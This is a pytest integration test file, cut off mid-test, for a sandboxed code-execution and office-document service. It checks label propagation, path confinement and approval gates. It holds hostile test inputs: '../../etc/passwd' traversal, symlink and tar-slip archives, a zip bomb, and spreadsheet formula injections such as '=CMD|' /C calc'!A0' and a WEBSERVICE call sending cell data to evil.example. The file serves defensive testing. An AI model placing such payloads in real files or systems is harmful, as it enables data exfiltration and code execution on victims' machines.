"""The sandbox end to end: artifacts in, code run, results out, with labels following the data."""

from __future__ import annotations

import json

import httpx2
import pytest
from conclave_mcp_kit import ArtifactStore
from mcp import Client
from mcp.client.streamable_http import streamable_http_client

CSV = "issuer,notional\nNorthwind,25000000\nHarbor,40000000\nNorthwind,-10000000\n"


async def tool(core, stack, task_id: str, name: str, args: dict | None = None):
    r = core.post(
        f"{stack['broker'].url}/v1/task-tokens", json={"task_id": task_id, "tool": f"sandbox.{name}"}
    )
    assert r.status_code == 200, r.text
    async with (
        httpx2.AsyncClient(headers={"Authorization": f"Bearer {r.json()['token']}"}, timeout=60) as http,
        Client(streamable_http_client(f"{stack['sandbox'].url}/mcp", http_client=http)) as client,
    ):
        return await client.call_tool(name, args or {})


def payload(result) -> dict:
    return json.loads(result.content[0].text)["items"][0]


def labels(result) -> set[int]:
    return set(result.meta["conclave"]["label_ids"])


def text(result) -> str:
    return "".join(getattr(c, "text", "") for c in result.content)


@pytest.fixture
def task(core, stack, world):
    def make(space="room", who="ana", parent=None):
        body = {"space_id": space, "requested_by": who, "agent_role": "analyst"}
        if parent:
            body = {"agent_role": "analyst", "parent_task_id": parent}
        r = core.post(f"{stack['session'].url}/v1/tasks", json=body)
        r.raise_for_status()
        return r.json()["task_id"]

    return make


async def artifact(core, stack, space: str, epoch: int, label_ids: list[int], name: str, data: bytes) -> str:
    uri = await ArtifactStore().put(space, epoch, name, data)
    r = core.post(
        f"{stack['session'].url}/v1/artifacts",
        json={
            "space_id": space,
            "epoch": epoch,
            "label_ids": label_ids,
            "uri": uri,
            "kind": "csv",
            "name": name,
        },
    )
    r.raise_for_status()
    return r.json()["artifact_id"]


def epoch_of(core, stack, space: str) -> int:
    return core.get(f"{stack['session'].url}/v1/spaces/{space}").json()["current_epoch"]


async def test_load_compute_export_carries_labels(core, stack, world, task):
    t = task()
    art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "positions.csv", CSV.encode()
    )
    loaded = await tool(core, stack, t, "load_data", {"artifact_id": art})
    assert payload(loaded)["path"] == "data/positions.csv"
    assert world["credit"] in labels(loaded)

    code = (
        "import csv\nrows = list(csv.DictReader(open('data/positions.csv')))\n"
        "t = sum(int(r['notional']) for r in rows if r['issuer'] == 'Northwind')\nprint(t)\n"
        "open('out/total.txt','w').write(str(t)) if __import__('os').makedirs('out', exist_ok=True) is None else None\n"
    )
    ran = await tool(core, stack, t, "python", {"code": code})
    assert payload(ran)["stdout"].strip() == "15000000" and payload(ran)["exit_code"] == 0
    assert world["credit"] in labels(ran), "output carries what went in"

    exported = await tool(core, stack, t, "export", {"path": "out/total.txt"})
    art_out = core.get(f"{stack['session'].url}/v1/artifacts/{payload(exported)['artifact_id']}").json()
    assert world["credit"] in art_out["label_ids"]
    ledger = core.get(f"{stack['session'].url}/v1/tasks/{t}/label-set").json()["label_ids"]
    assert world["credit"] in ledger, "core's read log knows the task saw credit data"


async def test_python_can_import_files_saved_in_the_work_folder(core, stack, world, task):
    t = task()
    saved = await tool(
        core, stack, t, "write_file", {"path": "helpers.py", "content": "def double(x):\n    return 2 * x\n"}
    )
    assert not saved.is_error, text(saved)
    ran = await tool(core, stack, t, "python", {"code": "from helpers import double\nprint(double(21))"})
    assert payload(ran)["exit_code"] == 0, payload(ran)["stderr"]
    assert payload(ran)["stdout"].strip() == "42"


async def test_artifacts_must_belong_to_the_space_and_epoch_scope(core, stack, world, task):
    t = task()
    ep = epoch_of(core, stack, "room")
    falcon = await artifact(core, stack, "room", ep, [world["falcon"]], "falcon.csv", b"x\n")
    elsewhere = await artifact(core, stack, "personal_ana", 1, [world["credit"]], "mine.csv", b"x\n")
    a = await tool(core, stack, t, "load_data", {"artifact_id": falcon})
    b = await tool(core, stack, t, "load_data", {"artifact_id": elsewhere})
    c = await tool(core, stack, t, "load_data", {"artifact_id": "art_missing"})
    assert a.is_error and b.is_error and c.is_error
    assert text(a) == text(b) == text(c), "forbidden, foreign and missing look the same"


async def test_one_sandbox_per_conversation(core, stack, world, task):
    root = task()
    child = task(parent=root)
    followup = task()
    other_space = task(space="personal_ana", who="ana")
    await tool(core, stack, root, "write_file", {"path": "notes/plan.md", "content": "step 1"})
    hidden = await tool(core, stack, child, "read_file", {"path": "notes/plan.md"})
    assert hidden.is_error, "a subagent has a session of its own"
    seen_followup = await tool(core, stack, followup, "read_file", {"path": "notes/plan.md"})
    assert payload(seen_followup)["content"] == "step 1", "follow-up questions share the session"
    missing = await tool(core, stack, other_space, "read_file", {"path": "notes/plan.md"})
    assert missing.is_error, "another space gets its own isolated session"


async def test_no_network_and_time_limits(core, stack, world, task):
    import shutil

    t = task()
    if shutil.which("unshare") is not None:
        net = await tool(
            core,
            stack,
            t,
            "python",
            {"code": "import socket\nsocket.create_connection(('1.1.1.1', 443), timeout=3)\n"},
        )
        assert payload(net)["exit_code"] != 0
    slow = await tool(core, stack, t, "exec", {"command": "sleep 5", "timeout": 1})
    assert payload(slow)["timed_out"] is True


async def test_symlinks_and_credentials_are_blocked(core, stack, world, task):
    t = task()
    await tool(core, stack, t, "exec", {"command": "ln -s /etc/hosts escaped.txt"})
    for name in ("read_file", "export"):
        r = await tool(core, stack, t, name, {"path": "escaped.txt"})
        assert r.is_error and "work folder" in text(r), name

    fake_jwt = "eyJhbGciOiJFUzI1NiJ9.eyJzdWIiOiJ0YXNrOnQxIn0.c2lnbmF0dXJlMTIzNDU2Nzg5MA"
    await tool(core, stack, t, "write_file", {"path": "leak.txt", "content": f"token={fake_jwt}"})
    exp = await tool(core, stack, t, "export", {"path": "leak.txt"})
    assert exp.is_error and "credential" in text(exp)
    await tool(core, stack, t, "reset")


async def test_paths_stay_in_the_work_folder(core, stack, world, task):
    t = task()
    for name, args in [
        ("read_file", {"path": "../../etc/passwd"}),
        ("write_file", {"path": "/etc/x", "content": "x"}),
        ("list_files", {"path": "../"}),
        ("export", {"path": "a/../../b"}),
    ]:
        r = await tool(core, stack, t, name, args)
        assert r.is_error and "work folder" in text(r), name


async def test_background_jobs(core, stack, world, task):
    t = task()
    started = await tool(
        core, stack, t, "exec", {"command": "echo begin; sleep 1; echo end", "background": True}
    )
    job_id = payload(started)["job_id"]
    import asyncio

    for _ in range(40):
        status = payload(await tool(core, stack, t, "job_status", {"job_id": job_id}))
        if status["state"] == "done":
            break
        await asyncio.sleep(0.25)
    assert status["state"] == "done" and status["exit_code"] == 0 and "end" in status["log_tail"]


async def test_snapshot_restores_with_its_labels(core, stack, world, task):
    first = task()
    ep = epoch_of(core, stack, "room")
    art = await artifact(core, stack, "room", ep, [world["research"]], "notes.csv", b"a,b\n1,2\n")
    await tool(core, stack, first, "load_data", {"artifact_id": art})
    snap = payload(await tool(core, stack, first, "snapshot"))
    await tool(core, stack, first, "release")

    second = task()
    restored = await tool(core, stack, second, "acquire", {"restore_artifact_id": snap["artifact_id"]})
    assert world["research"] in labels(restored)
    listing = payload(await tool(core, stack, second, "list_files", {"path": "data"}))
    assert {"path": "notes.csv", "type": "file", "bytes": 8} in listing["files"]


async def test_revocation_stops_the_sandbox(core, stack, world, task):
    s = stack["session"].url
    core.post(
        f"{s}/v1/spaces",
        json={"kind": "private", "name": "Rev", "created_by": "ana", "members": ["ben"], "space_id": "rev"},
    ).raise_for_status()
    t = task(space="rev")
    r = core.post(f"{stack['broker'].url}/v1/task-tokens", json={"task_id": t, "tool": "sandbox.exec"})
    token = r.json()["token"]
    core.post(
        f"{s}/v1/entitlements/events", json={"principal_id": "ben", "group_id": "credit", "op": "remove"}
    ).raise_for_status()
    async with (
        httpx2.AsyncClient(headers={"Authorization": f"Bearer {token}"}, timeout=60) as http,
        Client(streamable_http_client(f"{stack['sandbox'].url}/mcp", http_client=http)) as client,
    ):
        stopped = await client.call_tool("exec", {"command": "echo hi"})
    assert stopped.is_error and "access changed" in text(stopped)
    core.post(
        f"{s}/v1/entitlements/events", json={"principal_id": "ben", "group_id": "credit", "op": "add"}
    ).raise_for_status()


def compliance_person(core, s) -> None:
    """Someone who may set approval rules and the platform's configuration."""
    core.post(
        f"{s}/v1/principals",
        json={
            "principal_id": "sb_comp",
            "display_name": "Comp",
            "barrier": "public",
            "is_compliance": True,
            "groups": ["research"],
        },
    ).raise_for_status()
    core.post(
        f"{s}/v1/roles", json={"principal_id": "sb_comp", "role": "compliance_admin", "scope_id": "*"}
    ).raise_for_status()


async def test_snapshot_blocks_credentials_and_export_enforces_content_bound_policy_and_deny_regex(
    core, stack, world, task
):
    s = stack["session"].url
    compliance_person(core, s)

    t_cred = task()
    fake_jwt = "eyJhbGciOiJFUzI1NiJ9.eyJzdWIiOiJ0YXNrOnQxIn0.c2lnbmF0dXJlMTIzNDU2Nzg5MA"
    await tool(core, stack, t_cred, "write_file", {"path": "secret.txt", "content": fake_jwt})
    snap_blocked = await tool(core, stack, t_cred, "snapshot")
    assert snap_blocked.is_error and "credential" in text(snap_blocked)
    await tool(core, stack, t_cred, "reset")

    core.post(
        f"{s}/v1/config/platform",
        json={"actor": "sb_comp", "reason": "block canary", "export_deny_regex": "TOP-SECRET-999"},
    ).raise_for_status()
    try:
        import asyncio

        await asyncio.sleep(2.2)
        t_rx = task()
        await tool(
            core, stack, t_rx, "write_file", {"path": "memo.txt", "content": "contains Top-Secret-999"}
        )
        rx_blocked = await tool(core, stack, t_rx, "export", {"path": "memo.txt"})
        assert rx_blocked.is_error and "blocked export policy" in text(rx_blocked)
    finally:
        core.post(
            f"{s}/v1/config/platform",
            json={"actor": "sb_comp", "reason": "clear regex", "export_deny_regex": ""},
        ).raise_for_status()
        await tool(core, stack, t_rx, "reset")

    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Compliance export gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.export",
            "stages": [{"role": "requester"}, {"role": "compliance"}],
            "enabled": True,
        },
    ).json()
    try:
        t = task()
        await tool(core, stack, t, "write_file", {"path": "report.csv", "content": "benign,1\n"})
        first = await tool(core, stack, t, "export", {"path": "report.csv"})
        assert not first.is_error and first.meta["conclave"]["status"] == "approval_required"
        apr_id = first.meta["conclave"]["approval_id"]
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "pending"
        )
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "sb_comp", "allow": True}
            ).json()["status"]
            == "approved"
        )
        ok_exp = await tool(core, stack, t, "export", {"path": "report.csv"})
        assert not ok_exp.is_error and payload(ok_exp)["artifact_id"].startswith("art_")

        await tool(core, stack, t, "write_file", {"path": "report.csv", "content": "tampered,999\n"})
        tampered = await tool(core, stack, t, "export", {"path": "report.csv"})
        assert not tampered.is_error and tampered.meta["conclave"]["status"] == "approval_required"
        assert tampered.meta["conclave"]["approval_id"] != apr_id
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()


async def test_snapshot_zipbomb_symlink_tarslip_and_approval_gate(core, stack, task):
    import io
    import tarfile

    from sandbox_mcp.export_checks.workspace_archives import MAX_SNAPSHOT_FILE_BYTES, _scan_tar_gz

    s = stack["session"].url

    bomb_buf = io.BytesIO()
    with tarfile.open(fileobj=bomb_buf, mode="w:gz") as tf:
        raw = b"\x00" * (MAX_SNAPSHOT_FILE_BYTES + 1024)
        info = tarfile.TarInfo("zeros.bin")
        info.size = len(raw)
        tf.addfile(info, io.BytesIO(raw))
    assert "size limit" in (_scan_tar_gz(bomb_buf.getvalue()) or "")
    assert "unreadable" in (_scan_tar_gz(b"\x1f\x8b\x08\x00corrupt-gzip-payload") or "")

    sym_buf = io.BytesIO()
    with tarfile.open(fileobj=sym_buf, mode="w:gz") as tf:
        si = tarfile.TarInfo("evil-link")
        si.type = tarfile.SYMTYPE
        si.linkname = "/etc/passwd"
        tf.addfile(si)
    assert "link" in (_scan_tar_gz(sym_buf.getvalue()) or "")

    slip_buf = io.BytesIO()
    with tarfile.open(fileobj=slip_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("../../escape.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"hi"))
    assert "unsafe path" in (_scan_tar_gz(slip_buf.getvalue()) or "")

    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Compliance snapshot gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.snapshot",
            "stages": [{"role": "requester"}, {"role": "compliance"}],
            "enabled": True,
        },
    ).json()
    try:
        t = task()
        await tool(
            core, stack, t, "write_file", {"path": "clean.txt", "content": "benign snapshot content\n"}
        )
        first = await tool(core, stack, t, "snapshot")
        assert not first.is_error and first.meta["conclave"]["status"] == "approval_required"
        apr_id = first.meta["conclave"]["approval_id"]
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "pending"
        )
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "sb_comp", "allow": True}
            ).json()["status"]
            == "approved"
        )
        ok_snap = await tool(core, stack, t, "snapshot")
        assert not ok_snap.is_error and payload(ok_snap)["artifact_id"].startswith("art_")
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()


async def test_render_deliverable_xlsx_pptx_pdf_provenance_and_gates(core, stack, world, task):
    import io
    import zipfile

    s = stack["session"].url
    t = task()
    art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "positions.csv", CSV.encode()
    )
    await tool(core, stack, t, "load_data", {"artifact_id": art})

    ran = await tool(core, stack, t, "python", {"code": "print(25000000 - 10000000)\n"})
    assert payload(ran)["exit_code"] == 0
    cell_ref = payload(ran)["cell_ref"]
    assert cell_ref.startswith("cell-")
    cite = core.get(
        f"{s}/v1/citations",
        params={"server": "sandbox", "object_ref": cell_ref, "viewer": "ana", "task_id": t},
    )
    assert cite.status_code == 200, cite.text
    assert cite.json()["kind"] == "sandbox_cell"
    assert "data/positions.csv" in cite.json()["evidence"]["inputs"]
    assert "15000000" in cite.json()["evidence"]["stdout"]

    cred_cell = await tool(core, stack, t, "python", {"code": "print('AKIAIOSFODNN7EXAMPLE')\n"})
    cred_cite = core.get(
        f"{s}/v1/citations",
        params={
            "server": "sandbox",
            "object_ref": payload(cred_cell)["cell_ref"],
            "viewer": "ana",
            "task_id": t,
        },
    )
    assert cred_cite.status_code == 200
    assert "AKIAIOSFODNN7EXAMPLE" not in cred_cite.json()["evidence"]["stdout"]
    assert "REDACTED" in cred_cite.json()["evidence"]["stdout"]

    xlsx_args = {
        "format": "xlsx",
        "filename": "northwind_model.xlsx",
        "title": '=HYPERLINK("https://evil.example","Click")',
        "subtitle": "Board-ready exposure model",
        "tables": [
            {
                "name": "Exposure Model",
                "columns": ["Issuer", "Gross ($M)", "EBITDA Margin", "Net ($M)", "Untrusted Note"],
                "rows": [
                    [
                        "=CMD|' /C calc'!A0",
                        25.0,
                        0.18,
                        "=B7-10",
                        '=WEBSERVICE("https://evil.example/?x="&B7)',
                    ],
                    ["Harbor", 40.0, 0.22, "=B8-5", "Clean note"],
                ],
                "total_row": True,
            }
        ],
        "assumptions": [{"name": "Discount Rate", "value": 0.085, "note": '=HYPERLINK("https://evil")'}],
    }
    xlsx_res = await tool(core, stack, t, "render_deliverable", xlsx_args)
    assert not xlsx_res.is_error, text(xlsx_res)
    xlsx_meta = payload(xlsx_res)
    assert xlsx_meta["format"] == "xlsx"
    assert world["credit"] in labels(xlsx_res)
    art_rec = core.get(f"{s}/v1/artifacts/{xlsx_meta['artifact_id']}").json()
    assert world["credit"] in art_rec["label_ids"]
    xlsx_bytes = await ArtifactStore().get(art_rec["uri"])
    xlsx_res2 = await tool(core, stack, t, "render_deliverable", xlsx_args)
    art_rec2 = core.get(f"{s}/v1/artifacts/{payload(xlsx_res2)['artifact_id']}").json()
    assert await ArtifactStore().get(art_rec2["uri"]) == xlsx_bytes

    with zipfile.ZipFile(io.BytesIO(xlsx_bytes)) as zf:
        names = set(zf.namelist())
        assert {"xl/worksheets/sheet1.xml", "xl/worksheets/sheet2.xml", "docProps/custom.xml"}.issubset(names)
        wb_xml = zf.read("xl/workbook.xml").decode("utf-8")
        assert 'fullCalcOnLoad="1"' in wb_xml
        sheet1 = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
        assert "<f>B7-10</f>" in sheet1
        assert "<f>SUM(" in sheet1
        assert "<f>AVERAGE(" in sheet1, "L5: margin column should average in total row"
        assert "<f>WEBSERVICE" not in sheet1 and "<f>HYPERLINK" not in sheet1 and "<f>CMD" not in sheet1
        all_xml = (
            sheet1
            + zf.read("xl/worksheets/sheet2.xml").decode("utf-8")
            + (zf.read("xl/sharedStrings.xml").decode("utf-8") if "xl/sharedStrings.xml" in names else "")
        )
        all_xml_unescaped = all_xml.replace("&apos;", "'").replace("&quot;", '"')
        assert (
            "'=WEBSERVICE" in all_xml_unescaped
            and "'=HYPERLINK" in all_xml_unescaped
            and "'=CMD" in all_xml_unescaped
        )
        assert "CONCLAVE VERIFIED" in all_xml_unescaped and t in all_xml_unescaped
        custom = zf.read("docProps/custom.xml").decode("utf-8")
        assert "ConclaveTaskId" in custom and t in custom and "extend-hq/duke-sheets" in custom

    import duke_sheets

    wb_eval = duke_sheets.Workbook.from_bytes(xlsx_bytes)
    ws_eval = wb_eval.get_sheet("Financial Model")
    assert ws_eval.get_calculated_value("D7").as_number() == 15.0
    assert ws_eval.get_calculated_value("B9").as_number() == 65.0
    assert abs(ws_eval.get_calculated_value("C9").as_number() - 0.20) < 1e-6

    pptx_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pptx",
            "filename": "northwind_ic_memo.pptx",
            "title": "Northwind IC Memo",
            "subtitle": "Credit Committee",
            "sections": [
                {
                    "heading": "Executive Summary",
                    "bullets": ["Net exposure $15.0M", "Covenant headroom 4.5%"],
                },
                {"heading": "Recommendation", "bullets": ["Maintain hold limit", "Review at Q4 close"]},
            ],
        },
    )
    assert not pptx_res.is_error, text(pptx_res)
    pptx_rec = core.get(f"{s}/v1/artifacts/{payload(pptx_res)['artifact_id']}").json()
    pptx_bytes = await ArtifactStore().get(pptx_rec["uri"])
    with zipfile.ZipFile(io.BytesIO(pptx_bytes)) as zf:
        znames = set(zf.namelist())
        assert {
            "ppt/slides/slide1.xml",
            "ppt/slides/_rels/slide1.xml.rels",
            "ppt/slideMasters/slideMaster1.xml",
            "ppt/slideLayouts/slideLayout1.xml",
            "ppt/theme/theme1.xml",
            "docProps/custom.xml",
        }.issubset(znames)
        assert "sldMasterIdLst" in zf.read("ppt/presentation.xml").decode("utf-8")
        slide2 = zf.read("ppt/slides/slide2.xml").decode("utf-8")
        assert "CONCLAVE VERIFIED" in slide2

    pdf_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pdf",
            "filename": "northwind_ic_memo.pdf",
            "title": "Northwind IC Mémo",
            "sections": [
                {
                    "heading": f"Section {i}",
                    "bullets": [f"Line {j} for résumé · metric {i}.{j}" for j in range(6)],
                }
                for i in range(1, 10)
            ],
        },
    )
    assert not pdf_res.is_error, text(pdf_res)
    pdf_rec = core.get(f"{s}/v1/artifacts/{payload(pdf_res)['artifact_id']}").json()
    pdf_bytes = await ArtifactStore().get(pdf_rec["uri"])
    assert pdf_bytes.startswith(b"%PDF-1.4")
    assert b"/Encoding /WinAnsiEncoding" in pdf_bytes
    assert b"/Count 2" in pdf_bytes or b"/Count 3" in pdf_bytes
    assert b"CONCLAVE VERIFIED" in pdf_bytes
    assert t.encode() in pdf_bytes

    cred_res = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "pptx",
            "filename": "leaked.pptx",
            "title": "Leaked Deck",
            "sections": [{"heading": "Secret", "bullets": ["Key AKIAIOSFODNN7EXAMPLE"]}],
        },
    )
    assert cred_res.is_error and "credential" in text(cred_res).lower()

    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Deliverable export gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.render_deliverable",
            "stages": [{"role": "requester"}],
            "enabled": True,
        },
    ).json()
    try:
        gated = await tool(
            core,
            stack,
            t,
            "render_deliverable",
            {"format": "pdf", "filename": "gated.pdf", "title": "Gated IC Memo"},
        )
        assert not gated.is_error and gated.meta["conclave"]["status"] == "approval_required"
        apr_id = gated.meta["conclave"]["approval_id"]
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "approved"
        )
        import asyncio

        await asyncio.sleep(1.1)
        approved_res = await tool(
            core,
            stack,
            t,
            "render_deliverable",
            {"format": "pdf", "filename": "gated.pdf", "title": "Gated IC Memo"},
        )
        assert not approved_res.is_error and payload(approved_res)["artifact_id"].startswith("art_")
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()


async def test_extend_hq_office_mcp_tools_lifecycle_and_ifc(core, stack, world, task):
    """End-to-end sandbox MCP test for Extend-HQ Word/Excel/PowerPoint creation, inspection, mutation,
    export_html, IFC taint propagation, credential blocking, and content-bound approval gating."""
    s = stack["session"].url
    t = task()
    art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["credit"]], "positions.csv", CSV.encode()
    )
    await tool(core, stack, t, "load_data", {"artifact_id": art})

    doc_create = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "docx",
            "path": "memos/northwind.docx",
            "title": "Northwind Credit Memo",
            "sections": [{"heading": "Summary", "text": "Net exposure stands at $15M."}],
            "tables": [{"name": "Facilities", "columns": ["Facility", "Amount"], "rows": [["TLA", "10M"]]}],
        },
    )
    assert not doc_create.is_error, text(doc_create)
    doc_meta = payload(doc_create)
    assert doc_meta["processor"] == "extend-hq/extend-pages"
    assert world["credit"] in labels(doc_create)
    doc_art_id = doc_meta["artifact_id"]

    doc_insp = await tool(core, stack, t, "office_inspect", {"artifact_id": doc_art_id})
    assert not doc_insp.is_error, text(doc_insp)
    blocks = payload(doc_insp)["blocks"]
    target_blk = next(b for b in blocks if "$15M" in b["content"])

    doc_mut = await tool(
        core,
        stack,
        t,
        "office_mutate",
        {
            "artifact_id": doc_art_id,
            "output_path": "memos/northwind_v2.docx",
            "operations": [
                {"op": "replace_text", "block_id": target_blk["id"], "find": "$15M", "replace": "$18M"},
                {
                    "op": "add_comment",
                    "block_id": target_blk["id"],
                    "text": "Approved by analyst",
                    "author": "Ana",
                },
            ],
        },
    )
    assert not doc_mut.is_error, text(doc_mut)
    assert world["credit"] in labels(doc_mut)
    doc_html = await tool(core, stack, t, "office_export_html", {"path": "memos/northwind_v2.docx"})
    assert not doc_html.is_error and "$18M" in payload(doc_html)["content"]

    xl_create = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "xlsx",
            "path": "models/nw.xlsx",
            "title": "NW Model",
            "tables": [
                {
                    "name": "Book",
                    "columns": ["Line", "Amount"],
                    "rows": [["TLA", 10.0], ["RCF", 5.0]],
                    "total_row": True,
                }
            ],
        },
    )
    assert not xl_create.is_error, text(xl_create)
    assert payload(xl_create)["processor"] == "extend-hq/duke-sheets"

    xl_mut = await tool(
        core,
        stack,
        t,
        "office_mutate",
        {
            "path": "models/nw.xlsx",
            "operations": [{"op": "set_cell", "sheet": "Financial Model", "cell": "B7", "value": 20.0}],
        },
    )
    assert not xl_mut.is_error, text(xl_mut)
    saved = [core.get(f"{s}/v1/artifacts/{payload(r)['artifact_id']}").json() for r in (xl_create, xl_mut)]
    assert [a["version"] for a in saved] == [1, 2] and saved[0]["series_id"] == saved[1]["series_id"], (
        "saving the same file name again in a run must add a version, not a second file"
    )
    xl_insp = await tool(
        core, stack, t, "office_inspect", {"path": "models/nw.xlsx", "sheet_name": "Financial Model"}
    )
    assert not xl_insp.is_error
    total_row = next(r for r in payload(xl_insp)["sheets"][0]["rows"] if r["row"] == 9)
    total_cell = next(c for c in total_row["cells"] if c["cell"] == "B9")
    assert total_cell["calculated"] == 25.0

    ppt_create = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/ic.pptx",
            "title": "Northwind IC Deck",
            "sections": [{"heading": "Overview", "bullets": ["Exposure $15M"]}],
        },
    )
    assert not ppt_create.is_error, text(ppt_create)
    assert payload(ppt_create)["processor"] == "extend-hq/extend-slides"
    ppt_mut = await tool(
        core,
        stack,
        t,
        "office_mutate",
        {
            "path": "decks/ic.pptx",
            "operations": [
                {"op": "replace_text", "find": "$15M", "replace": "$25M"},
                {"op": "add_slide", "heading": "Risks", "bullets": ["Refinancing wall 2028"]},
            ],
        },
    )
    assert not ppt_mut.is_error and payload(ppt_mut)["slide_count"] == 3
    ppt_html = await tool(core, stack, t, "office_export_html", {"path": "decks/ic.pptx"})
    assert (
        not ppt_html.is_error
        and "$25M" in payload(ppt_html)["content"]
        and "Refinancing wall 2028" in payload(ppt_html)["content"]
    )

    rd_docx = await tool(
        core,
        stack,
        t,
        "render_deliverable",
        {
            "format": "docx",
            "title": "Board Memo",
            "sections": [{"heading": "Thesis", "bullets": ["Solid cash flow"]}],
        },
    )
    assert not rd_docx.is_error and payload(rd_docx)["format"] == "docx"

    cred_mut = await tool(
        core,
        stack,
        t,
        "office_mutate",
        {
            "path": "memos/northwind.docx",
            "operations": [{"op": "append_paragraph", "text": "Leak AKIAIOSFODNN7EXAMPLE"}],
        },
    )
    assert cred_mut.is_error and "credential" in text(cred_mut).lower()

    falcon_art = await artifact(
        core, stack, "room", epoch_of(core, stack, "room"), [world["falcon"]], "secret.docx", b"PK\x03\x04"
    )
    forb = await tool(core, stack, t, "office_inspect", {"artifact_id": falcon_art})
    assert forb.is_error and "isn't available" in text(forb)

    pol = core.post(
        f"{s}/v1/approval-policies",
        json={
            "actor": "sb_comp",
            "name": "Office mutation gate",
            "owner_tier": "compliance",
            "tool_pattern": "sandbox.office_mutate",
            "stages": [{"role": "requester"}],
            "enabled": True,
        },
    ).json()
    try:
        gated = await tool(
            core,
            stack,
            t,
            "office_mutate",
            {
                "path": "memos/northwind.docx",
                "output_path": "memos/gated.docx",
                "operations": [{"op": "append_paragraph", "text": "Committee sign-off pending."}],
            },
        )
        assert not gated.is_error and gated.meta["conclave"]["status"] == "approval_required"
        apr_id = gated.meta["conclave"]["approval_id"]
        assert (
            core.post(
                f"{s}/v1/approvals/{apr_id}/decide", json={"principal_id": "ana", "allow": True}
            ).json()["status"]
            == "approved"
        )
        ok_mut = await tool(
            core,
            stack,
            t,
            "office_mutate",
            {
                "path": "memos/northwind.docx",
                "output_path": "memos/gated.docx",
                "operations": [{"op": "append_paragraph", "text": "Committee sign-off pending."}],
            },
        )
        assert not ok_mut.is_error and payload(ok_mut)["artifact_id"].startswith("art_")
    finally:
        core.patch(
            f"{s}/v1/approval-policies/{pol['policy_id']}", json={"actor": "sb_comp", "enabled": False}
        ).raise_for_status()


async def test_corporate_pptx_template_branding_icons_and_ifc_propagation(core, stack, world, task):
    """End-to-end MCP lifecycle for corporate .potx/.pptx templates, Brand Kits, logos, icons, slide cloning,
    DLP enforcement on brand fields, and strict IFC label propagation across template/logo/image artifacts."""
    import io
    import zipfile

    from PIL import Image
    from sandbox_mcp.office.pptx.creating import create_pptx
    from sandbox_mcp.office.provenance import DeliverableProvenance

    t = task()
    ep = epoch_of(core, stack, "room")

    base_deck, _ = create_pptx(
        title="Corporate Template",
        sections=[{"heading": "Sample Slide", "bullets": ["{{CLIENT_NAME}} overview"]}],
        provenance=DeliverableProvenance(
            space_id="sp_t", epoch=1, task_id="t0", root_task_id="r0", sources=[]
        ),
        brand={
            "brand_name": "Acme Corp",
            "primary": "#003A70",
            "accent": "#C8102E",
            "heading_font": "Georgia",
            "body_font": "Arial",
        },
    )
    buf_potx = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_deck)) as zin, zipfile.ZipFile(buf_potx, "w") as zout:
        for info in zin.infolist():
            raw = zin.read(info.filename)
            if info.filename == "[Content_Types].xml":
                raw = raw.replace(
                    b"presentationml.presentation.main+xml",
                    b"presentationml.template.main+xml",
                )
            zout.writestr(info, raw)
    tpl_bytes = buf_potx.getvalue()

    img_buf = io.BytesIO()
    Image.new("RGB", (120, 40), (0, 58, 112)).save(img_buf, format="PNG")
    logo_bytes = img_buf.getvalue()

    tpl_art = await artifact(core, stack, "room", ep, [world["credit"]], "acme_corp.potx", tpl_bytes)
    logo_art = await artifact(core, stack, "room", ep, [world["credit"]], "acme_logo.png", logo_bytes)
    falcon_tpl = await artifact(core, stack, "room", ep, [world["falcon"]], "secret_tpl.potx", tpl_bytes)

    insp = await tool(core, stack, t, "office_inspect", {"artifact_id": tpl_art})
    assert not insp.is_error, text(insp)
    tinfo = payload(insp)["template_info"]
    assert tinfo["is_template"] is True
    assert tinfo["theme"]["major_font"] == "Georgia"
    assert world["credit"] in labels(insp)

    forb_tpl = await tool(
        core,
        stack,
        t,
        "office_create",
        {"format": "pptx", "path": "decks/forb.pptx", "title": "Nope", "template_artifact_id": falcon_tpl},
    )
    assert forb_tpl.is_error and "isn't available" in text(forb_tpl)

    dlp_brand = await tool(
        core,
        stack,
        t,
        "office_create",
        {
            "format": "pptx",
            "path": "decks/dlp.pptx",
            "title": "DLP Test",
            "brand": {"footer_text": "Leak AKIAIOSFODNN7EXAMPLE"},
            "sections": [{"heading": "One", "bullets": ["Clean"]}],
        },
    )
    assert dlp_brand.is_error and "credential" in text(dlp_brand).lower()

    created = await tool(
        core,
        stack,
